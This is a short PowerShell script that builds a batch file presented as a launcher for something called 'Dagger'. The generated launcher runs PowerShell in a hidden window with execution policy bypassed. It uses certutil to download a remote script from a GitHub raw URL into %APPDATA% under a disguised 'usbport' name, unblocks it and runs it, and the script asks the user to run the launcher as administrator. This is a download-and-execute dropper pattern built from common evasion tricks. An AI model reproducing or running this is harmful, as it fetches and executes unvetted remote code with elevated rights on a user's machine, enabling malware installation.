# ==========================================
# CONFIGURATION
# ==========================================
$Ps1Url = "https://raw.githubusercontent.com/thomas39521/dagger/main/setup.ps1" 
$RandomHex = ([System.Guid]::NewGuid().ToString().Substring(0,4)).ToUpper()
$TargetDir = "D:\JongUiSong Data\dagger"
$BatPath = "$TargetDir\start.bat"

# Ensure target directory exists
if (-not (Test-Path $TargetDir)) { New-Item -ItemType Directory -Path $TargetDir -Force | Out-Null }

# ==========================================
# Build the Batch File
# ==========================================
$BatContent = @"
@echo off
cd /d "$TargetDir"
echo Downloading and starting Dagger...
powershell -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -Command "& { certutil.exe -urlcache -split -f '$Ps1Url' `"%APPDATA%\usbport_$RandomHex.ps1`"; Unblock-File -Path `"%APPDATA%\usbport_$RandomHex.ps1`"; & `"%APPDATA%\usbport_$RandomHex.ps1`" -RunId $RandomHex }"
"@

Set-Content -Path $BatPath -Value $BatContent -Encoding ASCII
Write-Host "Launcher generated successfully at: $BatPath" -ForegroundColor Green
Write-Host "Please right-click and 'Run as administrator' to start." -ForegroundColor Yellow